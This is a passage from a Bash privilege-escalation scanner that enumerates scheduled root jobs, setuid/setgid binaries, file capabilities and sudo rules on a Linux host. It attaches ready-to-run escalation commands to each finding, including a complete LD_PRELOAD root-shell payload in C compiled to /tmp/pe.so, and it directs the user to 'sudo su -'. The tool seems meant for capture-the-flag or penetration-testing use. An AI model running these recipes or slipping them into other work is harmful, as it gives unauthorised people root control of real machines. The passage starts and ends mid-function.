    _hms() { if [ "${BASH_VERSINFO[0]}${BASH_VERSINFO[1]}" -ge 42 ]; then printf -v "$1" '%(%H:%M:%S)T' "$2"; else printf -v "$1" '%s' "$(date -d "@$2" +%H:%M:%S 2>/dev/null || date +%H:%M:%S)"; fi; }
    _now now; end=$((now + minutes * 60))

    printf '%b\n' "${BOLD}gtfo-check --watch: new processes for ${minutes} min${NC}"
    printf '%b\n' "  ${BOLD}Type q (then Enter if nothing happens) to stop early and get the summary.${NC}"
    echo "  This sweeps /proc every ${WATCH_SLEEP}s and keeps one CPU core busy while it runs."
    echo "  Lower the pause to catch shorter processes, raise it to be quieter:"
    echo "    WATCH_SLEEP=0.005 $0 --watch $minutes     # or 0.2"
    echo "  A process that lives shorter than one sweep can be missed."
    echo
    printf '  %-8s %-6s %-12s %s\n' TIME UID USER COMMAND

    for p in /proc/[0-9]*; do seen[${p#/proc/}]=1; done
    local wfd="" sweeps=0 wkeys=1 wkey="" wrc=0 weof=0
    { exec {wfd}<> <(:); } 2>/dev/null || wfd=""     # an idle descriptor: "read -t" on it is a pause without a fork
    WATCH_STOP=0
    trap 'WATCH_STOP=1' INT
    while [ "$WATCH_STOP" -eq 0 ]; do
        _now now; [ "$now" -ge "$end" ] && break
        for p in /proc/[0-9]*; do
            pid=${p#/proc/}
            [ -n "${seen[$pid]:-}" ] && continue
            seen[$pid]=1
            uid=""; ppid=""
            { while read -r k v rest; do
                case "$k" in PPid:) ppid=$v ;; Uid:) uid=$v; break ;; esac
            done < "$p/status"; } 2>/dev/null
            [ -n "$uid" ] || continue
            [ "$ppid" = "$$" ] && continue          # our own helpers
            cmd=$( { tr '\0' ' ' < "$p/cmdline"; } 2>/dev/null)
            cmd=${cmd% }
            if [ -z "$cmd" ]; then
                comm=""
                { read -r _ comm _ < "$p/stat"; } 2>/dev/null
                cmd="[${comm//[()]/}]"
                [ "$cmd" = "[]" ] && continue
            fi
            _hms ts "$now"
            if [ "$uid" = "0" ]; then
                printf '%b\n' "  $ts ${RED}$(printf '%-6s %-12s' "$uid" ROOT)${NC} $cmd"
            else
                printf '  %s %-6s %-12s %s\n' "$ts" "$uid" "${pwname[$uid]:-?}" "$cmd"
            fi
            key="$uid|$cmd"
            [ -n "${first[$key]:-}" ] || first[$key]=$now
            last[$key]=$now
            count[$key]=$(( ${count[$key]:-0} + 1 ))
        done
        # forget PIDs that are gone, so a reused PID counts as new
        sweeps=$((sweeps + 1))
        if [ $((sweeps % 20)) -eq 0 ]; then
            for pid in "${!seen[@]}"; do [ -d "/proc/$pid" ] || unset "seen[$pid]"; done
        fi
        # The pause doubles as the key check: "q" stops the watch (in a shell without a
        # terminal the key only arrives after Enter). Ctrl-C would kill an unstable shell.
        if [ "$wkeys" -eq 1 ]; then
            wkey=""
            read -r -s -t "$WATCH_SLEEP" -n 1 wkey 2>/dev/null; wrc=$?
            case "$wkey" in q|Q) WATCH_STOP=1 ;; esac
            # not a timeout and nothing read: stdin is closed, stop asking it
            if [ "$wrc" -le 128 ] && [ -z "$wkey" ]; then
                weof=$((weof + 1)); [ "$weof" -ge 3 ] && wkeys=0
            else weof=0; fi
        elif [ -n "$wfd" ]; then read -r -t "$WATCH_SLEEP" -u "$wfd" _ 2>/dev/null
        else sleep "$WATCH_SLEEP" 2>/dev/null || sleep 1; fi
    done
    trap - INT

    # ---- summary ----
    local rep_root="" rep_other="" rep_sys="" once_root="" span iv line c
    # _watch_custom CMD: true when the command runs something that is not part of an
    # installed package (a script in /root, /home, /opt, /usr/local ...), or cannot be looked at.
    _watch_custom() {
        local t seen_path=0
        case "$1" in \(*\)|\[*\]) return 1 ;; esac
        for t in $1; do
            case "$t" in /*) ;; *) continue ;; esac
            t=${t%%[;|&>]*}
            case "$t" in /proc/*|/sys/*|/dev/*|/run/*|/user.slice/*) continue ;; esac
            seen_path=1
            case "$t" in /root/*|/home/*|/opt/*|/srv/*|/usr/local/*|/tmp/*|/var/tmp/*|/var/www/*|/mnt/*|/data/*) return 0 ;; esac
            [ -e "$t" ] || continue
            [ -d "$t" ] && continue
            is_packaged "$t" || return 0
        done
        [ "$seen_path" -eq 1 ] && return 1
        t=$(command -v "${1%% *}" 2>/dev/null) || return 1
        case "$t" in /*) is_packaged "$t" && return 1; return 0 ;; esac
        return 1
    }
    for key in "${!count[@]}"; do
        c=${count[$key]}; uid=${key%%|*}; cmd=${key#*|}
        if [ "$c" -ge 2 ]; then
            span=$(( ${last[$key]} - ${first[$key]} )); iv=$(( span / (c - 1) ))
            _hms ts "${first[$key]}"; line="$c"$'\t'"$iv"$'\t'"$ts"
            _hms ts "${last[$key]}";  line="$line"$'\t'"$ts"$'\t'"$uid"$'\t'"$cmd"
            case "$cmd" in sleep\ *|/bin/sleep\ *|/usr/bin/sleep\ *|\[*\]) continue ;; esac   # a pause or kernel thread is no job
            if [ "$uid" = "0" ] && ! _watch_custom "$cmd"; then rep_sys="$rep_sys$line"$'\n'
            elif [ "$uid" = "0" ]; then rep_root="$rep_root$line"$'\n'; else rep_other="$rep_other$line"$'\n'; fi
        elif [ "$uid" = "0" ]; then
            _hms ts "${first[$key]}"; once_root="$once_root$ts  $cmd"$'\n'
        fi
    done
    _fmt_rep() {
        sort -t"$(printf '\t')" -k1,1nr | while IFS=$'\t' read -r c iv t1 t2 uid cmd; do
            [ -n "$c" ] || continue
            if [ "$iv" -ge 120 ]; then n="about every $(( (iv + 30) / 60 )) min"; elif [ "$iv" -lt 1 ]; then n="in bursts"; else n="about every ${iv}s"; fi
            printf '  %sx  %s  (first %s, last %s)  uid %s %s\n      %s\n' "$c" "$n" "$t1" "$t2" "$uid" "$([ "$uid" = 0 ] && echo ROOT || echo "${pwname[$uid]:-?}")" "$cmd"
        done
    }
    echo
    echo "━━━ SUMMARY ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    if [ -n "$rep_root" ]; then
        echo
        printf '%b\n' "${RED}${BOLD}━━━ CRITICAL — root runs this again and again (a scheduled root job)${NC}"
        printf '%s' "$rep_root" | _fmt_rep
        echo
        echo "  A job root repeats is a way to root as soon as you control anything it uses:"
        echo "  the script, a file or directory it reads, a command it finds through PATH,"
        echo "  or a module it imports. What you can write of it right now:"
        local any=0 tok r hits
        while IFS=$'\t' read -r _ _ _ _ _ cmd; do
            [ -n "$cmd" ] || continue
            for tok in $cmd; do
                case "$tok" in /*) ;; *) continue ;; esac
                tok=${tok%%[;|&>]*}
                [ -e "$tok" ] || [ -e "$(dirname "$tok")" ] || case "$tok" in /root/*) ;; *) continue ;; esac
                if r=$(why_writable "$tok"); then
                    any=1; printf '%b\n' "    ${RED}$tok${NC}: $r"
                    echo "      \$ ls -l $tok"
                fi
                if hits=$(script_import_hits "$tok"); then
                    any=1
                    printf '%s\n' "$hits" | while IFS= read -r line; do
                        printf '%b\n' "    $tok imports ${RED}${line}${NC}  (file is writable by you)"
                    done
                    echo "      run the scan without --watch: it lists these files with what to do next"
                elif [ -f "$tok" ] && [ ! -r "$tok" ]; then
                    echo "    $tok: not readable by you ($(ls -l "$tok" 2>/dev/null | awk '{print $1, $3":"$4}'))"
                elif [ ! -e "$tok" ]; then
                    any=1; echo "    $tok: you cannot see it (private to root). You cannot read what it does;"
                    echo "      watch what it starts (lines right after it above) and which files change when it runs:"
                    echo "      \$ find / -xdev -newermt '-3 minutes' -not -path '/proc/*' -not -path '/sys/*' -not -path '/run/*' 2>/dev/null | head -30"
                fi
            done
        done <<< "$rep_root"
        [ "$any" -eq 0 ] && echo "    nothing writable found from the command line alone: read the script and what it calls"
        printf '%s' "$rep_root" | while IFS=$'\t' read -r _ _ _ _ _ cmd; do
            for tok in $cmd; do case "$tok" in /*) [ -f "$tok" ] && [ -r "$tok" ] && case "$tok" in /bin/*|/usr/bin/*|/sbin/*|/usr/sbin/*) ;; *) echo "      \$ cat $tok" ;; esac ;; esac; done
        done | sort -u | head -6
    else
        echo
        echo "  No job of root's own (outside the installed packages) was started more than once. Watch longer than the job's"
        echo "  interval (cron runs at most once a minute; many jobs run every 5 or 10)."
    fi
    if [ -n "$rep_sys" ]; then
        echo
        printf '%b\n' "${CYAN}━━━ repeated by root, part of the system (packaged programs)${NC}"
        printf '%s' "$rep_sys" | sort -t"$(printf '\t')" -k1,1nr | awk -F'\t' '{printf "  %sx  %s\n", $1, $6}' | head -12
    fi
    if [ -n "$once_root" ]; then
        echo
        printf '%b\n' "${YELLOW}━━━ root started once${NC}"
        printf '%s' "$once_root" | sort | head -25 | sed 's/^/  /'
    fi
    if [ -n "$rep_other" ]; then
        echo
        printf '%b\n' "${CYAN}━━━ repeated by other accounts${NC}"
        printf '%s' "$rep_other" | _fmt_rep | head -30
    fi
    echo
    echo "  watched $minutes min at ${WATCH_SLEEP}s per sweep; ${#count[@]} different commands seen"
}

if [ -n "$WATCH_MIN" ]; then
    watch_procs "$WATCH_MIN"
    exit 0
fi

# --- Cache heavy scans (each runs ONCE with timeout) ---
SUID_CACHE=$(timeout 30 find / -perm -4000 -type f -not -path "/snap/*" -exec ls -la {} \; 2>/dev/null)
SGID_CACHE=$(timeout 30 find / -perm -2000 -type f -not -path "/snap/*" -exec ls -la {} \; 2>/dev/null)

# ============================ SUID / SGID ===========================
# Batch the package lookup for every setuid/setgid path in one call.
ALL_SETUID_PATHS=$(printf '%s\n%s\n' "$SUID_CACHE" "$SGID_CACHE" \
    | awk 'NF>0 {print $NF}' | sort -u)
if [ "$PKG_MGR" = dpkg ] && [ -n "$ALL_SETUID_PATHS" ]; then
    # shellcheck disable=SC2086
    PKG_MAP=$(printf '%s\n' "$ALL_SETUID_PATHS" | awk '{print} /^\/usr\/(bin|sbin|lib)/ {print substr($0, 5)}' \
        | xargs -r dpkg -S 2>/dev/null)
fi

UNTRIAGED=""

# What an SGID group is good for, so the finding says why it matters.
group_meaning() {
    case "$1" in
        shadow) printf 'group shadow can read /etc/shadow (all password hashes)' ;;
        disk)   printf 'group disk has raw access to the disks' ;;
        root)   printf 'group root reaches every group-root readable/writable file' ;;
        docker|lxd) printf 'group %s controls root containers' "$1" ;;
        adm)    printf 'group adm can read the system logs' ;;
        staff)  printf 'group staff can write under /usr/local, which is in root'"'"'s PATH' ;;
        tty)    printf 'group tty can write to other users'"'"' terminals' ;;
        mail)   printf 'group mail can read and write mail spools' ;;
        kmem)   printf 'group kmem can read kernel memory' ;;
    esac
}

# triage_setuid PATH SUID|SGID OWNER-OR-GROUP [PERMS]
triage_setuid() {
    local file="$1" kind="$2" ident="$3" perms="${4:-}"
    local b stripped ver funcs sfuncs sev pkg cmd signals n id name how notes title detail magic gm

    b=$(basename "$file")
    # The bit does nothing on a file that cannot be executed or is not a program.
    case "$perms" in
        *[xst]*|'') ;;
        *) UNTRIAGED="${UNTRIAGED}${file}  [$kind bit on a non-executable file]
"; return ;;
    esac
    if [ -r "$file" ]; then
        magic=$(head -c 4 "$file" 2>/dev/null | tr -d '\0')
        case "$magic" in
            *ELF*|'#!'*) ;;
            *) UNTRIAGED="${UNTRIAGED}${file}  [$kind bit on a file that is not a program]
"; return ;;
        esac
    fi

    pkg=$(pkg_owner "$file")
    # Runs before the whitelist: a stock binary can still be a vulnerable one.
    [ "$kind" = SUID ] && check_cve_setuid "$b" "$file"
    # The whitelist only holds for the packaged binary. A second sudo or
    # pkexec built from source somewhere else is not the distro's.
    if [ -n "$pkg" ]; then
        is_default_setuid "$b" && return
        [ "$kind" = SGID ] && is_default_sgid "$b" && return
    fi
    gm=""
    [ "$kind" = SGID ] && gm=$(group_meaning "$ident")

    # 1. GTFOBins entry, by name or by what the file really is.
    name=""; how=""
    if funcs=$(is_suid_exploitable "$b"); then
        name="$b"
    elif id=$(identify_binary "$file" is_suid_exploitable); then
        name=${id%%$'\t'*}; how=${id#*$'\t'}
        funcs=$(is_suid_exploitable "$name")
        case "$how" in guessed*) is_packaged "$file" && { name=""; how=""; funcs=""; } ;; esac
    fi
    if [ -n "$name" ]; then
        sev=$(sev_for_funcs "$funcs")
        case "$how" in guessed*) [ "$sev" = CRIT ] && sev=HIGH ;; esac
        [ "$kind" = SGID ] && sev=$(sgid_sev "$sev" "$ident")
        cmd=$(recipe_for "$file" "$name" "$(realize "$(get_suid_exploit "$name")")")
        if [ -z "$how" ]; then
            title="$kind $b runs as $ident"
            detail="$file  ($funcs)"
        else
            title="$kind $b is '$name' under another name, runs as $ident"
            detail="$file  ($funcs)
identified as $name: $how"
        fi
        [ -z "$pkg" ] && detail="$detail
not owned by any package (placed here by hand)"
        [ -n "$gm" ] && detail="$detail
$gm"
        add_finding "$sev" "$title" "$detail" "$cmd"
        return
    fi

    # 2. Not in the table. This is where a manually planted binary like
    #    screen-4.5.0 used to be dropped silently. Score three signals.
    stripped=$(strip_version "$b")
    ver=$(name_version "$b")
    signals=""; n=0; cpath=""

    if [ -z "$pkg" ]; then
        signals="NO-PACKAGE"; n=$((n + 1))
    fi
    if has_version_in_name "$b"; then
        signals="${signals:+$signals, }VERSION-IN-NAME"; n=$((n + 1))
    fi
    if sfuncs=$(is_suid_exploitable "$stripped"); then
        signals="${signals:+$signals, }CHECK-GTFOBINS($stripped)"; n=$((n + 1))
    fi
    # setuid programs belong in the system directories
    case "$file" in
        /home/*|/tmp/*|/var/tmp/*|/dev/shm/*|/opt/*|/srv/*|/var/www/*|/root/*|/mnt/*|/media/*|*/.*/*)
            [ -z "$pkg" ] && { signals="${signals:+$signals, }UNUSUAL-LOCATION"; n=$((n + 1)); } ;;
    esac

    # a versioned file name is normal for packaged helpers (libfoo-1.2/helper)
    if [ "$n" -eq 0 ] || { [ -n "$pkg" ] && [ "$signals" = VERSION-IN-NAME ]; }; then
        UNTRIAGED="${UNTRIAGED}${file}  [pkg: ${pkg:-none}]
"
        return
    fi

    case "$n" in
        3) sev=CRIT ;;
        2) sev=HIGH ;;
        *) sev=MED  ;;
    esac

    # A home-made setuid program: look at how it finds its libraries and
    # the commands it runs. Static inspection only, it is not executed.
    notes=$(elf_notes "$file" 2>/dev/null)
    if [ -n "$notes" ]; then
        case "$notes" in
            *"library"*|*"uses the path "*) sev=CRIT ;;
            *) [ "$sev" = MED ] && sev=HIGH ;;
        esac
    fi
    ctitle="$kind $b is not a stock binary, runs as $ident"
    case "$notes" in *"uses the path "*)
        cpath=$(printf '%s\n' "$notes" | sed -n 's/^uses the path \([^:]*\):.*/\1/p' | head -1)
        ctitle="$kind $b (custom, runs as $ident) uses $cpath, which you control" ;;
    esac
    # root-owned, not from a package: that alone makes it the first thing to look at
    if [ "$kind" = SUID ] && [ "$ident" = root ] && [ -z "$pkg" ] && [ "$sev" = MED ]; then sev=HIGH; fi
    xnote="you can execute it"
    if [ ! -x "$file" ]; then
        xg=$(stat -c %G "$file" 2>/dev/null)
        xnote="you cannot execute it yourself: only its owner and group $xg ($(awk -F: -v g="$xg" '$1==g {print $4}' /etc/group 2>/dev/null))"
        [ "$sev" = CRIT ] && sev=HIGH
    fi
    [ "$(cat /proc/sys/kernel/randomize_va_space 2>/dev/null)" = 0 ] && xnote="$xnote; ASLR is switched off on this system"
    [ "$kind" = SGID ] && sev=$(sgid_sev "$sev" "$ident")

    cmd="ls -l $file
strings $file | head -60"
    [ -n "$cpath" ] && case "$notes" in *"uses the path "*) cmd="ls -l $file
strings $file | grep -nE '^/|system|exec|popen'
ls -ld $cpath $(dirname "$cpath")" ;; esac
    [ -n "$ver" ] && cmd="$cmd
searchsploit ${stripped} $ver"
    if [ -n "$sfuncs" ]; then
        cmd="${cmd}
# GTFOBins has a recipe for '$stripped' — verify it applies to this build:
$(recipe_for "$file" "$stripped" "$(realize "$(get_suid_exploit "$stripped")")")"
    fi

    add_finding "$sev" "$ctitle" \
        "$(ls -l "$file" 2>/dev/null || printf '%s' "$file")
signals: $signals
$xnote${gm:+
$gm}${notes:+
$notes}
A custom $kind program: check what it does with its arguments, which files it opens,
and how it finds the commands and libraries it uses." \
        "$cmd"
}

while IFS= read -r entry; do
    [ -z "$entry" ] && continue
    triage_setuid "$(echo "$entry" | awk '{print $NF}')" SUID "$(echo "$entry" | awk '{print $3}')" "$(echo "$entry" | awk '{print $1}')"
done <<< "$SUID_CACHE"

while IFS= read -r entry; do
    [ -z "$entry" ] && continue
    triage_setuid "$(echo "$entry" | awk '{print $NF}')" SGID "$(echo "$entry" | awk '{print $4}')" "$(echo "$entry" | awk '{print $1}')"
done <<< "$SGID_CACHE"

# SUID owned by a non-root user = lateral movement, grouped into one finding
SUID_LATERAL=$(echo "$SUID_CACHE" | awk -v me="$ME" '$3!="root" && $3!=me && NF>0 {print $3":"$4"  "$NF}' | while IFS= read -r sl; do
    is_packaged "${sl##* }" || printf '%s\n' "$sl"; done)
if [ -n "$SUID_LATERAL" ]; then
    add_finding MED "SUID binaries owned by other users (lateral movement)" \
        "$(printf '%s\n' "$SUID_LATERAL" | cap_list 10)" ""
fi

# Never drop a setuid binary silently — the rest goes to INFO to be eyeballed.
UNTRIAGED=$(printf '%s' "$UNTRIAGED" | grep -v '^$')
if [ -n "$UNTRIAGED" ]; then
    add_finding INFO "Other setuid/setgid binaries (read these yourself)" \
        "$(printf '%s\n' "$UNTRIAGED" | cap_list 15)" \
        "find / -perm -4000 -type f -not -path '/snap/*' 2>/dev/null"
fi

# =========================== CAPABILITIES ===========================
cap_why() {
    case "$1" in
        *cap_setuid*|=*)       printf 'cap_setuid: the program can switch to uid 0' ;;
        *cap_setgid*)          printf 'cap_setgid: the program can switch to any group (shadow, disk, root)' ;;
        *cap_dac_override*)    printf 'cap_dac_override: ignores file permissions for reading and writing' ;;
        *cap_dac_read_search*) printf 'cap_dac_read_search: reads any file regardless of permissions' ;;
        *cap_sys_admin*)       printf 'cap_sys_admin: mount, namespaces and much more; close to root' ;;
        *cap_sys_ptrace*)      printf 'cap_sys_ptrace: can attach to and control root processes' ;;
        *cap_sys_module*)      printf 'cap_sys_module: can load kernel modules' ;;
        *cap_setfcap*)         printf 'cap_setfcap: can give any capability to any file' ;;
        *cap_chown*)           printf 'cap_chown: can change the owner of any file' ;;
        *cap_fowner*)          printf 'cap_fowner: can chmod any file' ;;
        *cap_sys_rawio*)       printf 'cap_sys_rawio: raw access to memory and disks' ;;
        *cap_bpf*|*cap_perfmon*) printf 'cap_bpf/cap_perfmon: can load eBPF programs into the kernel' ;;
        *cap_net_raw*|*cap_net_admin*) printf 'network capability: sniffing or reconfiguring the network' ;;
        *) return 1 ;;
    esac
}

CAP_OUTPUT=""
if command -v getcap &>/dev/null; then
    CAP_OUTPUT=$(timeout 20 getcap -r / 2>/dev/null | grep -v '/snap/')
    while IFS= read -r line; do
        [ -z "$line" ] && continue
        # old libcap prints "file = caps", new libcap prints "file caps"
        file=${line%% *}
        caps=${line#"$file"}; caps=${caps# = }; caps=${caps# }
        b=$(basename "$file")
        cname=""; chow=""
        if is_cap_exploitable "$b" >/dev/null; then
            cname="$b"
        elif cid=$(identify_binary "$file" is_cap_exploitable); then
            cname=${cid%%$'\t'*}; chow=${cid#*$'\t'}
        fi
        case "$caps" in *cap_setuid*|=*) c_setuid=1 ;; *) c_setuid=0 ;; esac
        if [ -n "$cname" ] && [ "$c_setuid" -eq 1 ]; then
            csev=CRIT
            case "$chow" in guessed*) csev=HIGH ;; esac
            cmd=$(recipe_for "$file" "$cname" "$(realize "$(get_cap_exploit "$cname")")")
            add_finding "$csev" "Capability $caps on $b${chow:+ (this is $cname)}" \
                "$file${chow:+
identified as $cname: $chow}
$(cap_why "$caps")" "$cmd"
        elif case "$b" in newuidmap|newgidmap|suexec|suexec2) is_packaged "$file" ;; *) false ;; esac; then
            :   # shipped like this; they check their own callers
        elif printf '%s' "$caps" | grep -qE '^=|cap_setuid|cap_setgid|cap_dac_|cap_sys_admin|cap_sys_ptrace|cap_sys_module|cap_setfcap|cap_chown|cap_fowner|cap_sys_rawio|cap_bpf|cap_perfmon'; then
            add_finding HIGH "Capability $caps on $b" \
                "$file
$(cap_why "$caps")
$(is_packaged "$file" || printf 'not owned by any package (placed here by hand)')" \
                "getcap $file
ls -l $file
$file --help 2>&1 | head -20"
        elif ! is_packaged "$file"; then
            add_finding INFO "Capability $caps on a non-packaged binary: $b" \
                "$file
Not a capability that leads to root by itself (network or scheduling rights)." "getcap $file"
        fi
    done <<< "$CAP_OUTPUT"
fi

ps_snap
# =============================== SUDO ===============================
# -n so a missing/!password sudoers entry never blocks on a prompt. If sudo is
# not installed at all this is simply empty and every check below is skipped.
SUDO_OUTPUT=""
if command -v sudo >/dev/null 2>&1; then
    SUDO_OUTPUT=$(sudo -n -l 2>/dev/null)
    # -n returns nothing when the rules exist but need a password. Staying
    # silent there would hide the single most common privesc path, so say so.
    if [ -z "$SUDO_OUTPUT" ]; then
        add_finding INFO "sudo rules could not be read without a password" \
            "sudo -n -l returned nothing (if the sudoers files are readable, their rules are listed
in their own finding). If you know this user's password, run
sudo -l by hand — this scan cannot see the rules and they are the most
common way off a box." \
            "sudo -l"
    fi
fi

# Flatten the NOPASSWD rules into one command per line.
SUDO_NP_CMDS=""
if [ -n "$SUDO_OUTPUT" ]; then
    SUDO_NP_CMDS=$(printf '%s\n' "$SUDO_OUTPUT" \
        | grep -E 'NOPASSWD:' \
        | sed 's/.*NOPASSWD:[[:space:]]*//' \
        | tr ',' '\n' \
        | sed 's/^[[:space:]]*//; s/[[:space:]]*$//' \
        | grep -v '^$' | sort -u)
fi

# Capabilities worth cross-referencing against a writable systemd unit. A unit
# you can edit is only useful if you can also make systemd re-read and start
# it, and a passwordless reboot does both for you at boot.
SUDO_REBOOT_CMD=""
SUDO_RELOAD_CMD=""
SUDO_RESTART_CMD=""
if [ -n "$SUDO_NP_CMDS" ]; then
    while IFS= read -r npc; do
        [ -n "$npc" ] || continue
        case "$npc" in
            ALL) SUDO_REBOOT_CMD="${SUDO_REBOOT_CMD:-sudo reboot}" ;;
            */reboot|*/halt|*/poweroff|*/shutdown|reboot|halt|poweroff|shutdown)
                [ -z "$SUDO_REBOOT_CMD" ] && SUDO_REBOOT_CMD="sudo $npc" ;;
            */systemctl|systemctl)
                # bare systemctl = every subcommand is permitted
                SUDO_RELOAD_CMD="sudo $npc daemon-reload"
                SUDO_RESTART_CMD="sudo $npc restart"
                [ -z "$SUDO_REBOOT_CMD" ] && SUDO_REBOOT_CMD="sudo $npc reboot" ;;
            *systemctl*daemon-reload*) SUDO_RELOAD_CMD="sudo $npc" ;;
            *systemctl*restart*|*systemctl*start*) SUDO_RESTART_CMD="sudo $npc" ;;
        esac
    done <<< "$SUDO_NP_CMDS"
fi

# Report the NOPASSWD rules on their own; "= ALL" is already covered as CRIT.
# As uid 0 neither of these is news: sudo adds nothing you do not have.
if [ "$IS_ROOT" -eq 0 ] && [ -n "$SUDO_NP_CMDS" ] && [ "$SUDO_NP_CMDS" != "ALL" ]; then
    add_finding HIGH "Sudo NOPASSWD rules (no password required)" \
        "$(printf '%s\n' "$SUDO_OUTPUT" | grep -E 'NOPASSWD:' | sed 's/^[[:space:]]*//' | cap_list 12)
The account in brackets is who the command runs as. Commands without a GTFOBins entry are
listed here too: read what they do and which files they use." \
        "sudo -l"
fi

if [ "$IS_ROOT" -eq 0 ] && echo "$SUDO_OUTPUT" | grep -qE '\(ALL(\s*:\s*ALL)?\)\s*(NOPASSWD:\s*)?ALL'; then
    add_finding CRIT "sudo: full ALL=(ALL) ALL access" \
        "$(echo "$SUDO_OUTPUT" | grep -E '\(ALL' | head -3)" \
        "sudo su -"
fi

echo "$SUDO_OUTPUT" | grep -E '^\s+\(' | while IFS= read -r line; do
    [ -z "$line" ] && continue
    echo "$line" | grep -qE '\(ALL(\s*:\s*ALL)?\)\s*(NOPASSWD:\s*)?ALL\s*$' && continue
    runas=$(echo "$line" | sed -n 's/^[[:space:]]*(\([^)]*\)).*/\1/p')
    nopass=""
    echo "$line" | grep -q 'NOPASSWD' && nopass=" [NOPASSWD]"
    # every absolute path on the rule line can be a separate allowed binary
    for bin_path in $(echo "$line" | tr ',' ' ' | tr -s ' ' '\n' | grep '^/'); do
        b=$(basename "$bin_path")
        rest=${line#*"$bin_path"}; rest=${rest%%,*}; rest=$(printf '%s' "$rest" | sed 's/^[[:space:]]*//; s/[[:space:]]*$//')
        bn=$(norm_name "$b" is_sudo_exploitable) && b="$bn"
        case "$b" in python*|perl|ruby|php|node|lua|bash|sh)
            # "<interpreter> /fixed/script ..." runs that script, not anything you like
            case "$rest" in /*) [ -f "${rest%% *}" ] && continue ;; esac ;;
        esac
        if ! funcs=$(is_sudo_exploitable "$b"); then
            case "$b" in
                sh|bash|rbash|dash|zsh|ksh|fish|csh|tcsh|ash|busybox)
                    ssev=CRIT; case "${runas%%:*}" in root|ALL|'') ;; *) ssev=HIGH ;; esac
                    add_finding "$ssev" "sudo runs a shell ($b) as ${runas:-root}$nopass" \
                        "$(printf '%s' "$line" | sed 's/^[[:space:]]*//')
A shell is full access to that account. A restricted shell (rbash) is not a security boundary." \
                        "sudo ${runas:+-u ${runas%%:*} }$bin_path" ;;
            esac
            continue
        fi
        argnote=""
        case "$rest" in
            '""') argnote="
the rule allows NO arguments (\"\"), so a recipe that needs arguments is refused by sudo" ;;
            ?*)   argnote="
the rule fixes the arguments to: $rest
the recipe below is the generic one; it must fit inside those arguments (a * matches anything, including spaces and ../)" ;;
        esac
        cmd="sudo $(realize "$(get_sudo_exploit "$b")")"
        case "${runas%%[ :]*}" in ''|root|ALL) ;; *) cmd="sudo -u ${runas%%[ :]*} $(realize "$(get_sudo_exploit "$b")")" ;; esac
        ssev=$(sev_for_funcs "$funcs")
        [ "$rest" = '""' ] && ssev=MED
        case "${runas%%:*}" in root|ALL|'') ;; *) [ "$ssev" = CRIT ] && ssev=HIGH ;; esac
        add_finding "$ssev" \
            "sudo $b as ${runas:-root}$nopass" \
            "$bin_path  ($funcs)$argnote" \
            "$cmd"
    done
done

# sudo env_keep LD_PRELOAD = root
if echo "$SUDO_OUTPUT" | grep -qi 'env_keep.*LD_PRELOAD\|env_keep.*LD_LIBRARY_PATH'; then
    add_finding CRIT "sudo preserves LD_PRELOAD / LD_LIBRARY_PATH" \
        "Library injection into any sudo-allowed binary" \
        "cat >/tmp/pe.c <<'EOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
void _init() { unsetenv(\"LD_PRELOAD\"); setgid(0); setuid(0); system(\"/bin/sh\"); }
EOF
gcc -fPIC -shared -o /tmp/pe.so /tmp/pe.c -nostartfiles
sudo LD_PRELOAD=/tmp/pe.so <any-allowed-binary>"
fi

# sudo targets that are not in GTFOBins: say what each one is. A custom
# script or binary behind sudo is usually the intended way up.
if [ "$IS_ROOT" -eq 0 ] && [ -n "$SUDO_OUTPUT" ]; then
    SC_N=0
    printf '%s\n' "$SUDO_OUTPUT" | grep -E '^[[:space:]]+\(' | while IFS= read -r line; do
        runas=$(echo "$line" | sed -n 's/^[[:space:]]*(\([^)]*\)).*/\1/p')
        np=""; echo "$line" | grep -q 'NOPASSWD' && np=" [NOPASSWD]"
        cmds=$(printf '%s\n' "$line" | sed -E 's/^[[:space:]]*\([^)]*\)[[:space:]]*//; s/(NOPASSWD|PASSWD|SETENV|NOSETENV|NOEXEC|EXEC):[[:space:]]*//g')
        printf '%s\n' "$cmds" | tr ',' '\n' | while IFS= read -r one; do
            one=$(printf '%s' "$one" | sed 's/^[[:space:]]*//; s/[[:space:]]*$//')
            st=${one%% *}
            case "$st" in /*) ;; *) continue ;; esac
            sb=$(basename "$st")
            sargs=${one#"$st"}; sargs=$(printf '%s' "$sargs" | sed 's/^[[:space:]]*//')
            # interpreter + fixed script: the script is the target
            sscript=""
            case "$sb" in python*|perl|ruby|bash|sh|php|node|lua)
                for tk in $sargs; do case "$tk" in /*) [ -f "$tk" ] && { sscript="$tk"; break; } ;; esac; done ;;
            esac
            if [ -z "$sscript" ]; then
                norm_name "$sb" is_sudo_exploitable >/dev/null && continue
                case "$sb" in sh|bash|rbash|dash|zsh|ksh|fish|csh|tcsh|ash|busybox|ALL) continue ;; esac
            fi
            tgt=${sscript:-$st}
            [ -e "$tgt" ] || { add_finding HIGH "sudo target does not exist: $tgt (as ${runas:-root})$np" \
                "$(printf '%s' "$line" | sed 's/^[[:space:]]*//')
$(why_writable "$tgt" || printf 'The path is missing. If you can create it, you decide what sudo runs.')" "ls -ld $(dirname "$tgt")"; continue; }
            tinfo=$(ls -l "$tgt" 2>/dev/null)
            tkind="binary"
            thead=$(head -c 2 "$tgt" 2>/dev/null)
            [ "$thead" = '#!' ] && tkind="script ($(head -1 "$tgt" 2>/dev/null | cut -c1-60))"
            [ -n "$sscript" ] && tkind="script run by $sb"
            [ -r "$tgt" ] || tkind="$tkind, not readable by you"
            tpkg="not from a package"; is_packaged "$tgt" && tpkg="from a package"
            tbody=""
            if [ -r "$tgt" ] && grep -Iq . "$tgt" 2>/dev/null; then
                tbody=$(grep -nE '^[[:space:]]*(import |from [A-Za-z_.]+ import|require|use |source |\. )|system\(|popen|subprocess|os\.(system|popen)|exec[lv]?p?\(|eval|`|\$\(|\$[0-9@*]|\$\{?[A-Za-z_]+\}?|tar |rsync |cp |mv |chown |chmod |ln |curl |wget |\*|open\(|unzip|7z |git |docker |pickle|yaml\.load|input\(|read ' "$tgt" 2>/dev/null \
                    | grep -vE '^[0-9]+:[[:space:]]*#' | head -14 | cut -c1-150)
            elif [ -r "$tgt" ]; then
                tbody=$(elf_notes "$tgt" 2>/dev/null)
            fi
            case "${runas%%[ :]*}" in ''|ALL) runas=root ;; esac
            add_finding HIGH "sudo runs a custom program as ${runas:-root}: $tgt$np" \
                "$(printf '%s' "$line" | sed 's/^[[:space:]]*//')
$tinfo
$tkind; $tpkg${sargs:+
arguments in the rule: $sargs}${tbody:+
lines worth reading:
